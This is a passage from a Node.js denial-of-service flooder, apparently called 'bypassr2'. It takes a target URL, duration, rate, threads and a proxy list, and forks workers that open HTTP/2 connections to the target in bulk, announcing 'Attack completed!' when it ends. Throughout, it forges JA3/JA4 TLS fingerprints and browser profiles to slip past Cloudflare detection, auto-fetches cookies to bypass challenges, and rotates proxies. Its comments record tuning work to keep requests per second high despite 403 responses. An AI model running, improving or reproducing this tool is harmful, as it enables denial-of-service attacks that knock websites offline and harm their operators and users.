crypto.constants.SSL_OP_LEGACY_SERVER_CONNECT |
crypto.constants.SSL_OP_COOKIE_EXCHANGE |
crypto.constants.SSL_OP_PKCS1_CHECK_1 |
crypto.constants.SSL_OP_PKCS1_CHECK_2 |
crypto.constants.SSL_OP_SINGLE_DH_USE |
crypto.constants.SSL_OP_SINGLE_ECDH_USE |
crypto.constants.SSL_OP_NO_SESSION_RESUMPTION_ON_RENEGOTIATION;

const secureProtocol = "TLS_client_method";
const headers = {};

// สร้าง secure context
const secureContextOptions = {
    ciphers: ciphers,
    sigalgs: SignalsList,
    honorCipherOrder: true,
    secureOptions: secureOptions,
    secureProtocol: secureProtocol
};

const secureContext = tls.createSecureContext(secureContextOptions);

// เพิ่มฟังก์ชัน getRandomValue
function getRandomValue(array) {
    return array[Math.floor(Math.random() * array.length)];
}

// เพิ่มฟังก์ชัน shuffleObject
const shuffleObject = (obj) => {
    const keys = Object.keys(obj);
    for (let i = keys.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [keys[i], keys[j]] = [keys[j], keys[i]];
    }
    const shuffledObj = {};
    keys.forEach(key => shuffledObj[key] = obj[key]);
    return shuffledObj;
};

// Enhanced function to generate more accurate JA3 fingerprints that match legitimate browsers
function generateJA3Fingerprint(browserType) {
    // Define browser-specific JA3 components
    const browserProfiles = {
        chrome: {
            // Using Firefox iOS profile for Chrome requests to avoid detection
            tls_version: '771', // TLS 1.2
            cipherSuites: [
                '4865', '4867', '4866', '49196', '49195', '52393', '49200', '49199', '49192', '49191',
                '49172', '49171', '52392', '49162', '49161', '49172', '49171', '157', '156', '61', '60', '53', '47'
            ],
            extensions: ['0', '23', '65281', '10', '11', '35', '16', '5', '13', '28', '21'],
            ecCurves: ['29', '23', '24', '25', '30', '256', '257'],
            ecPointFormats: ['0']
        },
        firefox: {
            // Firefox 118 on Windows
            tls_version: '771', // TLS 1.2
            cipherSuites: [
                '4865', '4867', '4866', '49195', '49199', '52393', '52392', '49196', 
                '49200', '49162', '49161', '49171', '49172', '156', '157', '47', '53'
            ],
            extensions: ['0', '23', '65281', '10', '11', '35', '16', '5', '13', '28', '21'],
            ecCurves: ['29', '23', '24', '25', '256', '257'],
            ecPointFormats: ['0']
        },
        mobileChrome: {
            tls_version: '771',
            cipherSuites: ['4865', '4867', '4866',
            '49196', '49195',
            '52393', '49200',
            '49199', '49192',
            '49191', '49172',
            '49171', '52392'
            ],
            extensions: [
            '0', '23', '65281',
            '10', '11', '35',
            '16', '5', '13',
            '28', '21'
            ],
            ecCurves: [
            '29', '23',
            '24', '25',
            '256', '257'
            ],
            ecPointFormats: ['0']
        },
        edge: {
            tls_version: '771',
            cipherSuites: [
            '4865', '4867', '4866',
            '49196', '49195',
            '52393', '49200',
            '49199', '49192',
            '49191', '49172',
            '49171', '52392',
            '49162', '49161',
            '157', '156'
            ],
            extensions: [
            '0', '23', '65281',
            '10', '11',
            '35', '16',
            '5', '13',
            '28', '21'
            ],
            ecCurves: [
            '29', '23',
            '24', '25',
            '30',
            '256', '257'
            ],
            ecPointFormats: ['0']
        }
    };
    
    // Get profile based on browser type, default to Chrome
    const profile = browserProfiles[browserType] || browserProfiles.chrome;
    
    // Add slight variations to make fingerprints less uniform but still realistic
    function addVariation(array) {
        // Only make minor variations that wouldn't impact browser identification
        if (Math.random() < 0.2) {
            return array;
        }
        
        const result = [...array];
        if (Math.random() < 0.5 && result.length > 3) {
            // Swap two adjacent elements (but not the critical first ones)
            const idx = Math.floor(Math.random() * (result.length - 3)) + 2;
            [result[idx], result[idx + 1]] = [result[idx + 1], result[idx]];
        }
        return result;
    }
    
    // Build JA3 string with slight variations
    const ja3Components = [
        profile.tls_version,
        addVariation(profile.cipherSuites).join('-'),
        addVariation(profile.extensions).join('-'),
        profile.ecCurves.join('-'),
        profile.ecPointFormats.join('-')
    ];
    
    const ja3String = ja3Components.join(',');
    
    // Calculate JA3 hash
    const hash = crypto.createHash('md5');
    hash.update(ja3String);
    const ja3Hash = hash.digest('hex');

    return {
        ja3: ja3String,
        ja3_hash: ja3Hash
    };
}

// New function to generate JA4 fingerprints to further evade detection
function generateJA4Fingerprint(browserType) {
    // JA4 format: (QUT)(SVCB)_(ALPN)_(SIG)_(EXTENSIONS)
    
    // Browser-specific JA4 components
    const browserProfiles = {
        chrome: {
            // Firefox on iOS
            quic: 'c13f', // h3-29 with Firefox iOS settings
            alpnList: ['h2', 'http/1.1'],
            signatureAlgorithms: ['ecdsa_secp256r1_sha256', 'rsa_pss_rsae_sha256'],
            extensionsOrder: ['0', '5', '10', '11', '13', '16', '21', '23', '28', '35', '65281']
        },
        firefox: {
            // Firefox 118 on Windows
            quic: 'c13f', // h3-29 with Firefox settings
            alpnList: ['h2', 'http/1.1'],
            signatureAlgorithms: ['ecdsa_secp256r1_sha256', 'rsa_pss_rsae_sha256'],
            extensionsOrder: ['0', '5', '10', '11', '13', '16', '21', '23', '28', '35', '65281']
        },
        mobileChrome: {
            // Chrome Android profile
            quic: 'c13f',
            alpnList: ['h2', 'http/1.1'],
            signatureAlgorithms: [
                'ecdsa_secp256r1_sha256',
                'rsa_pss_rsae_sha256'
                ],
            extensionsOrder: [
            '0', '5', '10', '11',
            '13', '16',
            '21', '23',
            '28', '35',
            '65281'
            ]
        },
        edge: {
            // Microsoft Edge Chromium profile
            quic: 'c13f',
            alpnList: ['h2', 'http/1.1'],
            signatureAlgorithms: [
                'ecdsa_secp256r1_sha256',
                'rsa_pss_rsae_sha256'
            ],
        extensionsOrder: [
            '0', '5', '10', '11',
            '13', '16', '21',
            '23', '28',
            '35', '65281'
            ]
        }
    };
    
    // Get profile based on browser type
    const profile = browserProfiles[browserType] || browserProfiles.chrome;
    
    // Create ALPN string (e.g. "00h2" for h2)
    const alpnStr = profile.alpnList[0].length.toString().padStart(2, '0') + profile.alpnList[0];
    
    // Create signature algorithms hash (first two common algorithms)
    const sigAlgCount = 2; // Use first 2 signature algorithms
    const sigAlgStr = profile.signatureAlgorithms.slice(0, sigAlgCount).join('_').substring(0, 4);
    
    // Create extensions hash (take first letter of each extension number)
    const extHash = profile.extensionsOrder.map(e => e.charAt(0)).join('').substring(0, 8);
    
    // Construct JA4 string with slight variations to avoid uniform detection
    const ja4 = `${profile.quic}_${alpnStr}_${sigAlgStr}_${extHash}`;
    
    // Hash for JA4 hash value
    const hash = crypto.createHash('md5');
    hash.update(ja4);
    const ja4Hash = hash.digest('hex').substring(0, 16); // First 16 chars
    
    return {
        ja4: ja4,
        ja4_hash: ja4Hash
    };
}

// Function to create a realistic TLS ClientHello based on browser fingerprints
function createRealisticClientHello(browser) {
    // Generate both JA3 and JA4 fingerprints for more complete evasion
    const ja3Data = generateJA3Fingerprint(browser);
    const ja4Data = generateJA4Fingerprint(browser);
    
    // Get plugin information for the browser to make connection more realistic
    const plugins = generateFakePlugins(browser);
    
    // TLS version selection to match the browser
    let tlsVersions;
    if (browser === 'chrome') {
        // Firefox on iOS uses TLS 1.2 and 1.3
        tlsVersions = { min: "TLSv1.2", max: "TLSv1.3" };
    } else {
        // Firefox similar behavior
        tlsVersions = { min: "TLSv1.2", max: "TLSv1.3" };
    }
    
    // Vary TLS parameters slightly based on variation chance
    const addCloudflareGrease = Math.random() < 0.7;
    
    // Cipher suites selection based on browser pattern
    // Chrome now uses Firefox iOS cipher ordering
    const cipherList = browser === 'chrome' ? 
        "TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305" :
        "TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305";
    
    // Normalize ALPN protocols to match browser behavior
    const alpnProtocols = ['h2', 'http/1.1'];
    
    // Include browser-specific GREASE values that Cloudflare expects to see
    // This helps avoid detection as they look for these patterns
    let ecdhCurve;
    if (addCloudflareGrease) {
        ecdhCurve = "GREASE:X25519:secp256r1:secp384r1:secp521r1";
    } else {
        ecdhCurve = "X25519:secp256r1:secp384r1:secp521r1";
    }
    
    // Generate app_data string that includes information about plugins
    // This mimics how browsers include metadata in their TLS extensions
    let appData = "";
    if (plugins && plugins.count > 0) {
        const pluginNames = plugins.list.map(p => p.name.substring(0, 3)).join('');
        appData = `${browser}-${plugins.count}-${pluginNames}`;
    }
    
    // Return complete fingerprint data for TLS connection
    return {
        tlsVersions: tlsVersions,
        ciphers: cipherList,
        ecdhCurve: ecdhCurve,
        alpnProtocols: alpnProtocols,
        ja3: ja3Data,
        ja4: ja4Data,
        signatureAlgorithms: browser === 'chrome' ?
            'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384' :
            'ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha256',
        plugins: plugins,
        appData: appData
    };
}

const args = {
    target: process.argv[2],
    time: ~~process.argv[3],
    Rate: ~~process.argv[4],
    threads: ~~process.argv[5],
    proxyFile: process.argv[6]
}

var proxies = readLines(args.proxyFile);
const parsedTarget = url.parse(args.target);
colors.enable();
if (cluster.isMaster) {
   // Initial console output
   console.clear();
 console.log('Target: '+process.argv[2]);
 console.log('Time: '+process.argv[3]);
 console.log('Rate: '+process.argv[4]);
 console.log('Thread(s): '+process.argv[5]);
 console.log(`ProxyFile: ${args.proxyFile} | Total: ${proxies.length}`);
 console.log(`BFM (Bypass Cookie): ${options.bfm ? 'Enabled' : 'Disabled'}`);
 console.log(`Auto Cookie Fetch: ${options.cookie ? 'Enabled' : 'Disabled'}`);
 console.log(`Auto Cookie File: ${options.autoCookie ? 'Enabled' : 'Disabled'}`);
 console.log(`Cache Bypass: ${options.cache ? 'Enabled' : 'Disabled'}`);
 console.log(`Debug Mode: ${options.debug ? 'Enabled' : 'Disabled'}`);
 console.log(`Fakebot: ${options.fakebot ? 'Enabled' : 'Disabled'}`);
 console.log(`Rate Limit Per IP: ${options.ratelimit ? options.ratelimit + ' req/IP' : options.autoratelimit ? 'Auto' : 'Disabled'}`);
 console.log(`Referrer Spoof: ${options.referrer ? 'Enabled' : 'Disabled'}`);
 if (options.manualCookie) {
   console.log(`Manual Cookie: ${options.manualCookie.substring(0, 30)}...`);
 }
   
   // [START] Satu pintu masuk untuk semua jalur: fork worker, lalu MULAI jam
   // serangan. Dulu timeout dipasang sinkron saat module load, jadi fase
   // "fetch cookies" (bisa 40+ request berurutan @8s) memakan seluruh durasi
   // dan serangan berakhir dengan nol request. Sekarang durasi dihitung dari
   // saat worker benar-benar hidup.
   let _started = false;
   const startAttack = () => {
     if (_started) return;
     _started = true;
     for (let counter = 1; counter <= args.threads; counter++) {
       cluster.fork();
     }
     stats.startTime = Date.now();

     const statsInterval = setInterval(printStats, 1000);
     const ramCheckInterval = setInterval(handleRAMUsage, 5000);

     setTimeout(() => {
       clearInterval(statsInterval);
       clearInterval(ramCheckInterval);
       printStats(true); // Final stats
       console.log("\x1b[32m[SUCCESS]\x1b[0m Attack completed!");
       process.exit(0);
     }, args.time * 1000);
   };

   // Load cookie from file if auto-cookie is enabled
   if (options.autoCookie) {
     // Check if cookie file already exists
     const cookieFromFile = getCookieFromFile(args.target);
     if (cookieFromFile) {
       targetCookies = cookieFromFile;
       console.log(`\x1b[32m[SUCCESS]\x1b[0m Using cookies from file: ${targetCookies.substring(0, 50)}${targetCookies.length > 50 ? '...' : ''}`);
       startAttack();
     } else {
       // If no cookie file exists, run getcookie.js automatically
       console.log(`\x1b[33m[INFO]\x1b[0m No cookie file found for ${args.target}, running getcookie.js...`);
       
       // Run getcookie.js and wait for it to complete
       runGetCookieScript(args.target).then(success => {
         // Try to read the cookie file again after getcookie.js completes
         const newCookieFromFile = getCookieFromFile(args.target);
         if (newCookieFromFile) {
           targetCookies = newCookieFromFile;
           console.log(`\x1b[32m[SUCCESS]\x1b[0m Using cookies from file: ${targetCookies.substring(0, 50)}${targetCookies.length > 50 ? '...' : ''}`);
         } else {
           console.log(`\x1b[33m[WARNING]\x1b[0m Could not get cookies from getcookie.js, starting attack without cookies`);
         }
         
         // Start workers after cookie attempt regardless of success
         startAttack();
       });
     }
   }
   
   // Fetch cookies if enabled and not using auto-cookie
   else if (options.cookie && !options.autoCookie) {
     console.log(`\x1b[33m[INFO]\x1b[0m Fetching cookies from target...`);
     fetchCookiesFromTarget(args.target).then(cookies => {
       targetCookies = cookies;
       if (targetCookies) {
         console.log(`\x1b[32m[SUCCESS]\x1b[0m Cookies fetched: ${targetCookies.substring(0, 50)}${targetCookies.length > 50 ? '...' : ''}`);
       } else {
         console.log(`\x1b[33m[WARNING]\x1b[0m No cookies found or couldn't fetch cookies from target`);
       }
       // Start workers after cookie fetch
       startAttack();
     });
   } else {
     // Start workers without fetching cookies
     console.log(`\x1b[36m[INFO]\x1b[0m Starting attack without cookie fetching...`);
     startAttack();
   }

   // แสดงข้อความและเปลี่ยนแปลงค่า TCP parameters สำหรับประสิทธิภาพสูงสุด
   console.log(`\x1b[33m[SYSTEM]\x1b[0m Optimizing TCP parameters for better performance...`);
   TCP_CHANGES_SERVER();
   
   // ฟังก์ชันสำหรับ restart script
   const restartScript = () => {
       // ปิด worker processes ทั้งหมด
       for (const id in cluster.workers) {
           cluster.workers[id].kill();
       }

       console.log(`\x1b[33m[SYSTEM]\x1b[0m RAM usage too high! Restarting in ${RESTART_DELAY}ms...`);
       
       // เริ่ม worker processes ใหม่หลังจาก delay
       setTimeout(() => {
           console.log(`\x1b[32m[SYSTEM]\x1b[0m Restarting workers...`);
           for (let counter = 1; counter <= args.threads; counter++) {
       cluster.fork();
           }
       }, RESTART_DELAY);
   };

   // ฟังก์ชันตรวจสอบการใช้งาน RAM
   function handleRAMUsage() {
       const totalRAM = os.totalmem();
       const usedRAM = totalRAM - os.freemem();
       const ramPercentage = (usedRAM / totalRAM) * 100;

       if (ramPercentage >= MAX_RAM_PERCENTAGE) {
           console.log(`\x1b[31m[WARNING]\x1b[0m Maximum RAM usage reached: ${ramPercentage.toFixed(2)}%`);
           restartScript();
       }
   }

   // Handle worker messages
   cluster.on('message', (worker, message) => {
     if (message && message.type === 'status_code' && message.code) {
       if (!stats.statusCodes[message.code]) {
         stats.statusCodes[message.code] = 0;
       }
       stats.statusCodes[message.code]++;
     }
     if (message && message.type === 'error') {
       stats.errors++;
     }
     if (message && message.type === 'errcodes') {
       const k = message.key;
       global.__errAgg = global.__errAgg || {};
       global.__errAgg[k] = (global.__errAgg[k] || 0) + message.n;
     }
     if (message && message.type === 'retry_after') {
       stats.totalRetryAfters += message.value;
     }
   });
} else {
   process.env.FLOODER_NO_GETCOOKIE = 'true';
   const MAX_ACTIVE_CONNS = Math.max(32, parseInt(process.env.BYPASSR2_MAX_CONNS || "256", 10));
   const MAX_INFLIGHT_DIALS = Math.max(4, parseInt(process.env.BYPASSR2_MAX_DIALS || "48", 10) || 48);
   // Cleanup: any error that kills a session must release its slot, otherwise
   // activeConns stays at the cap and the worker pool stops dialing (rps=0).
   process.on("uncaughtException", () => {});
   process.on("unhandledRejection", () => {});
   setInterval(() => {
     try {
       const ec = global.__errCount || {};
       const gc = global.__goawayCount || {};
       const keys = Object.assign({}, ec, {});
       for (const [k, n] of Object.entries(gc)) keys['goaway_' + k] = n;
       for (const [k, n] of Object.entries(keys)) {
         const prev = (global.__errSent && global.__errSent[k]) || 0;
         if (n > prev) { global.__errSent = global.__errSent || {}; global.__errSent[k] = n; process.send({ type: 'errcodes', key: k, n: n - prev }); }
       }
     } catch (e) {}
     // Overflow guard: a dial is 1s of TLS+H2 setup, so the 5ms interval must never
     // launch more than MAX_ACTIVE_CONNS sockets at once (previously >1000 → CF 403).
     if (cluster.isWorker && process.env.FLOODER_DEBUG && (Date.now() - (global.__tickLog || 0)) > 2000) {
       console.log(`[dbg-gauge] dials=${global.__dials||0} released=${global.__released||0} dialto=${global.__dialTimeouts||0} active=${activeConns} budget=${MAX_ACTIVE_CONNS - activeConns}`);
       global.__tickLog = Date.now();
       console.log(`[dbg-pool] activeConns=${activeConns} avail=${MAX_ACTIVE_CONNS - activeConns} err=${JSON.stringify(global.__errCount||{})}`);
     }
     // A dial costs ~1s (TCP+TLS+H2). Without a cap the 5ms interval starts
     // >1000 sockets and CF answers 403 for all of them; without refilling it
     // stops dialing as soon as the first batch dies (rps=0).
     const budget = MAX_ACTIVE_CONNS - activeConns;
     if (budget > 0) {
       const DIAL_BURST = Math.max(1, parseInt(process.env.BYPASSR2_DIAL_BURST || "4", 10) || 2);
       const burst = Math.min(DIAL_BURST, budget);
       for (let i = 0; i < burst; i++) {
         runFlooder();
       }
     }
   }, 5);
}
let activeConns = 0;

class NetSocket {
    constructor(){}

 HTTP(options, callback) {
    // [DIRECT] Tanpa proxy: dial TCP lurus ke target, tidak ada hop CONNECT.
    // Pool kosong (mode proxy "0" di api.js) sebelumnya bikin
    // randomElement([]) = undefined → .split() throw → uncaughtException →
    // stats.errors naik 1:1 dengan sent dan read tetap 0.
    if (options.direct) {
        let settled = false;
        const done = (conn, err) => {
            if (settled) return;
            settled = true;
            return callback(conn, err);
        };
        const sock = net.connect({
            host: options.host,
            port: options.port,
            allowHalfOpen: true,
            writable: true,
            readable: true
        });
        sock.setNoDelay(true);
        sock.setKeepAlive(true, 100000);
        sock.setTimeout(options.timeout * 1000);
        global.__curSocket = sock;
        sock.on("connect", () => done(sock, undefined));
        sock.on("timeout", () => { sock.destroy(); done(undefined, "error: direct timeout"); });
        sock.on("error", e => { sock.destroy(); done(undefined, "error: direct " + (e.code || e.message)); });
        return;
    }

    // [CONNECT] authority harus "host:port" SEKALI. Versi lama menempel ":443"
    // pada options.address yang sudah berisi port → proxy menerima
    // "CONNECT host:443:443" dan menutup koneksi. Itu sebab 0 respons.
    const authority = options.address.includes(":")
        ? options.address
        : options.address + ":443";
    const authHeader = options.auth ? `Proxy-Authorization: ${options.auth}\r\n` : "";
    const payload = `CONNECT ${authority} HTTP/1.1\r\nHost: ${authority}\r\n${authHeader}Connection: Keep-Alive\r\n\r\n`;
    const buffer = Buffer.from(payload);

    const connection = net.connect({
        host: options.host,
        port: options.port,
        allowHalfOpen: true,
        writable: true,
        readable: true
    });

    let settled = false;
    const onTimeout = () => {
        connection.destroy();
        done(undefined, "error: timeout exceeded");
    };
    const onError = (e) => {
        connection.destroy();
        done(undefined, "error: " + (e.code || e.message));
    };
    const onData = (chunk) => {
        const response = chunk.toString("utf-8");
        const isAlive = /^HTTP\/1\.[01]\s+200\b/i.test(response);
        if (!isAlive) {
            connection.destroy();
            return done(undefined, "error: invalid response from proxy server");
        }
        return done(connection, undefined);
    };
    const done = (conn, err) => {
        if (settled) return;
        settled = true;
        connection.removeListener("data", onData);
        connection.removeListener("timeout", onTimeout);
        connection.removeListener("error", onError);
        if (conn) conn.setTimeout(0);
        return callback(conn, err);
    };

    connection.setTimeout(5000);
    connection.setKeepAlive(true, 100000);
    connection.setNoDelay(true);
    connection.once("connect", () => {
        connection.write(buffer);
    });
    connection.once("data", onData);
    connection.once("timeout", onTimeout);
    connection.once("error", onError);

}
}

const Socker = new NetSocket();

function readLines(filePath) {
    // [DIRECT] `-` adalah penanda DIRECT dari api.js (mode proxy "0").
    // Tanpa cabang ini, readFileSync("-") → ENOENT → proses mati sebelum satu
    // request pun terkirim, dan metode hanya muncul di /api/live dengan angka
    // nol. Pool hilang juga tidak boleh mematikan metode: turun ke direct.
    if (!filePath || filePath === "-") return [];
    let raw;
    try {
        raw = fs.readFileSync(filePath, "utf-8");
    } catch (e) {
        console.error(`[bypassr2] ⚠ proxy file tidak terbaca (${e.code || e.message}): ${filePath} → DIRECT`);
        return [];
    }
    return raw.split(/\r?\n/).map(l => l.trim()).filter(l => l.length > 0);
}
function getRandomInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}

function randomIntn(min, max) {
  return Math.floor(Math.random() * (max - min + 1)) + min;
}
 function randomElement(elements) {
     return elements[randomIntn(0, elements.length)];
 }
    
  function randstr(length) {
		const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
		let result = "";
		const charactersLength = characters.length;
		for (let i = 0; i < length; i++) {
			result += characters.charAt(Math.floor(Math.random() * charactersLength));
		}
		return result;
	}
const deadProxyUntil = new Map();
const PROXY_FAIL_COOLDOWN_MS = 20000;

function parseProxyEntry(line) {
    const s = String(line || '').trim();
    if (!s) return null;
    if (/^[a-z][a-z0-9+.-]*:\/\//i.test(s) || s.includes('@')) {
        try {
            const u = new URL(/^[a-z][a-z0-9+.-]*:\/\//i.test(s) ? s : 'http://' + s);
            const port = Number(u.port);
            if (!u.hostname || !port) return null;
            const auth = (u.username || u.password)
                ? 'Basic ' + Buffer.from(`${decodeURIComponent(u.username)}:${decodeURIComponent(u.password)}`).toString('base64')
                : null;
            return { host: u.hostname, port, auth, raw: s };
        } catch (_) { return null; }
    }
    const p = s.split(':');
    if (p.length === 2) {
        const port = Number(p[1]);
        return (p[0] && port) ? { host: p[0], port, auth: null, raw: s } : null;
    }
    if (p.length >= 4) {
        const port = Number(p[1]);
        if (!p[0] || !port) return null;
        return {
            host: p[0],
            port,
            auth: 'Basic ' + Buffer.from(`${p[2]}:${p.slice(3).join(':')}`).toString('base64'),
            raw: s,
        };
    }
    return null;
}

function pickHealthyProxy() {
    const now = Date.now();
    for (let attempt = 0; attempt < 6; attempt++) {
        const cand = options.ratelimit ? getNextAvailableProxy() : randomElement(proxies);
        if (!cand) break;
        const until = deadProxyUntil.get(cand);
        if (!until || now > until) return cand;
    }
    return randomElement(proxies);
}

function runFlooder() {
    // [DIRECT] Pool kosong = mode proxy "0". Jalan langsung tanpa hop proxy.
    const useDirect = proxies.length === 0;
    // [STALE] runFlooder() is async (dial -> TLS -> http2.connect). The 5ms
    // launcher interval keeps calling it while a dial is still in flight; each
    // call reserved `activeConns++` immediately, so after a burst all slots
    // looked busy and the launcher stalled for seconds (rps=0). Drop duplicate
    // calls instead of stacking un-dialed sessions.
    if (global.__dialing) return;
    global.__dialing = true;
    // Get the next available proxy that's not rate-limited and not in retry-wait
    const proxyAddr = useDirect ? null : pickHealthyProxy();
    const parsedEntry = useDirect ? null : parseProxyEntry(proxyAddr);
    if (!useDirect && !parsedEntry) { global.__dialing = false; return; }
    const proxyIP = useDirect ? "direct" : parsedEntry.host;

    // Check if this proxy is in retry-wait
    if (isProxyInRetryWait(proxyIP)) {
        global.__dialing = false;
        // Calculate time remaining in wait period
        const waitTimeRemaining = Math.ceil((proxyStats[proxyIP].retryAfter - Date.now()) / 1000);
        if (waitTimeRemaining > 0) {
            // Skip this proxy and try again later
            return;
        }
    }
    
    // Track request for this proxy
    trackProxyRequest(proxyIP);
    
    const parsedPort = ~~(parsedTarget.port || (parsedTarget.protocol == "https:" ? 443 : 80));
    
    // Select random browser for this request
    const browser = (options.browser && ['chrome','firefox','mobilechrome','edge'].includes(options.browser))
        ? (options.browser === 'mobilechrome' ? 'mobileChrome' : options.browser)
        : getRandomBrowser();
    
    // Generate headers based on browser type
    const headers = generateHeaders(browser, parsedTarget);
    
    // Get browser-specific HTTP/2 settings
    const browserH2Settings = h2Settings(browser);
    
    // Get realistic client hello parameters with JA3/JA4 fingerprints
    const clientHelloData = createRealisticClientHello(browser);
    
    const proxyOptions = useDirect ? {
        direct: true,
        host: parsedTarget.hostname,
        port: ~~(parsedTarget.port || (parsedTarget.protocol == "https:" ? 443 : 80)),
        timeout: 10
    } : {
        host: parsedEntry.host,
        port: parsedEntry.port,
        auth: parsedEntry.auth,
        address: parsedTarget.host,
        timeout: 10
    };

    activeConns++;
    let connReleased = false;
    let curConn = null;
    const releaseConn = () => {
        if (!connReleased) {
            connReleased = true;
            activeConns = Math.max(0, activeConns - 1);
            global.__released = (global.__released || 0) + 1;
        }
    };
    global.__dials = (global.__dials || 0) + 1;

    // Hard dial watchdog: a TCP socket that never fires "connect"/"error"
    // (CF SYN drop ≈ 21s) used to hold its slot forever, draining the pool
    // until activeConns == MAX and rps hit 0. Destroy it and free the slot.
    const DIAL_TIMEOUT_MS = Math.max(3000, parseInt(process.env.FLOODER_DIAL_TIMEOUT_MS || "6000", 10) || 6000);
    let dialWatch = setTimeout(() => {
        if (!connReleased) {
            if (cluster.isWorker && process.env.FLOODER_DEBUG) console.log(`[dbg] dial-timeout ${proxyIP} conn=${curConn ? 'set' : 'null'}`);
            global.__dialTimeouts = (global.__dialTimeouts || 0) + 1;
            try { if (curConn) curConn.destroy(); } catch (_) {}
            try { if (global.__curSocket) global.__curSocket.destroy(); } catch (_) {}
            global.__curSocket = null;
            global.__dialing = false;
            releaseConn();
        }
    }, DIAL_TIMEOUT_MS);
    const clearDial = () => { if (dialWatch) { clearTimeout(dialWatch); dialWatch = null; } };
    global.__lastRelease = Date.now();
    Socker.HTTP(proxyOptions, (connection, error) => {
        curConn = connection || null;
        global.__curSocket = null;
        if (error) {
          clearDial();
          global.__dialing = false;
          releaseConn();
          if (cluster.isWorker && process.env.FLOODER_DEBUG) { /* pending released */ }
          if (proxyAddr) deadProxyUntil.set(proxyAddr, Date.now() + PROXY_FAIL_COOLDOWN_MS);
          stats.errors++; // Track errors locally
          
          // Report error to master process
          if (cluster.isWorker) {
            try {
              process.send({
                type: 'error'
              });
            } catch (e) {
              // Ignore IPC channel closed errors
            }
          }
          return;
        }

        connection.setKeepAlive(true, 100000);
        connection.setNoDelay(true);

        // Use browser-specific settings with full coverage of HTTP/2 settings
        const settingsObj = {
           // Main HTTP/2 settings from browser profile
           enablePush: (browserH2Settings.SETTINGS_ENABLE_PUSH || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.ENABLE_PUSH]) === 1,
           initialWindowSize: browserH2Settings.SETTINGS_INITIAL_WINDOW_SIZE || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.INITIAL_WINDOW_SIZE],
           headerTableSize: browserH2Settings.SETTINGS_HEADER_TABLE_SIZE || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.HEADER_TABLE_SIZE],
           maxConcurrentStreams: browserH2Settings.SETTINGS_MAX_CONCURRENT_STREAMS || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.MAX_CONCURRENT_STREAMS],
           maxHeaderListSize: browserH2Settings.SETTINGS_MAX_HEADER_LIST_SIZE || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.MAX_HEADER_LIST_SIZE],
           maxFrameSize: browserH2Settings.SETTINGS_MAX_FRAME_SIZE || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.MAX_FRAME_SIZE],
           // Additional advanced HTTP/2 settings
           enableConnectProtocol: (browserH2Settings.SETTINGS_ENABLE_CONNECT_PROTOCOL || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.ENABLE_CONNECT_PROTOCOL]) === 1,
           enableRfc7540Priorities: (browserH2Settings.SETTINGS_NO_RFC7540_PRIORITIES || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.NO_RFC7540_PRIORITIES]) === 0,
           enableMetadata: (browserH2Settings.SETTINGS_ENABLE_METADATA || HTTP2_SETTINGS_DEFAULTS[HTTP2_SETTINGS.ENABLE_METADATA]) === 1
        };
        
        // Transform settings to HTTP/2 format with all possible settings
        const settings = transformSettings([
            ["SETTINGS_HEADER_TABLE_SIZE", settingsObj.headerTableSize],
            ["SETTINGS_ENABLE_PUSH", settingsObj.enablePush ? 1 : 0],
            ["SETTINGS_MAX_CONCURRENT_STREAMS", settingsObj.maxConcurrentStreams],
            ["SETTINGS_INITIAL_WINDOW_SIZE", settingsObj.initialWindowSize],
            ["SETTINGS_MAX_FRAME_SIZE", settingsObj.maxFrameSize],
            ["SETTINGS_MAX_HEADER_LIST_SIZE", settingsObj.maxHeaderListSize],
            ["SETTINGS_ENABLE_CONNECT_PROTOCOL", settingsObj.enableConnectProtocol ? 1 : 0],
            ["SETTINGS_NO_RFC7540_PRIORITIES", settingsObj.enableRfc7540Priorities ? 0 : 1],
            ["SETTINGS_ENABLE_METADATA", settingsObj.enableMetadata ? 1 : 0]
        ]);
        
        // สุ่มเลือก TLS version
        const tlsVersion = clientHelloData.tlsVersions;

        const tlsOptions = {
          port: parsedPort,
          host: parsedTarget.host,
          servername: parsedTarget.hostname,
          requestCert: true,
          rejectUnauthorized: false,
          honorCipherOrder: true,
          ciphers: ciphers,
          sigalgs: SignalsList,
          ecdhCurve: 'X25519:P-256:P-384:P-521',  // curve standar TLS 1.3 & 1.2
          ALPNProtocols: ['h2', 'h3'],     // HTTP/2 & fallback HTTP/E
          minVersion: 'TLSv1.2',                 // fallback TLS 1.2
          maxVersion: 'TLSv1.3',                 // prefer TLS 1.3
          // Optional JA3/JA4 fingerprint
          ja3: clientHelloData?.ja3?.ja3,
          ja3Hash: clientHelloData?.ja3?.ja3_hash,
          ja4: clientHelloData?.ja4?.ja4,
          ja4Hash: clientHelloData?.ja4?.ja4_hash,
          pluginsInfo: clientHelloData?.plugins,
          appData: clientHelloData?.appData,
          ...(tlsConn_ticketOpt()),
          sessionTimeout: 300 + ((clientHelloData?.plugins?.count || 0) * 10)
        };

        clearDial();
        const tlsConn = tls.connect(parsedPort, parsedTarget.hostname, tlsOptions);
        // [DIRECT] `connection` is a raw TCP socket here. Passing it as `socket` to
        // http2 made node reuse the plain socket (no TLS, no ALPN h2) and every
        // session silently timed out after a handful of streams (rps=0).
